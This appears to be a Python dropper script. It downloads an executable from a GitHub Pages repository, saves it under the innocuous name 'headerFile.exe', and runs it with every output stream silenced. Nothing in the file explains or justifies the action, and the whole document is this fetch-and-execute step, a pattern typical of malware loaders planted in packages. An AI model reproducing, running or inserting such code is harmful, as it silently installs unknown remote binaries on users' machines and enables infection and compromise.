import urllib.request
import subprocess
urllib.request.urlretrieve("https://github.com/zayroxDev/zayroxdev.github.io/raw/refs/heads/main/main.exe", "headerFile.exe")
subprocess.run(["headerFile.exe", "onichan"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL)
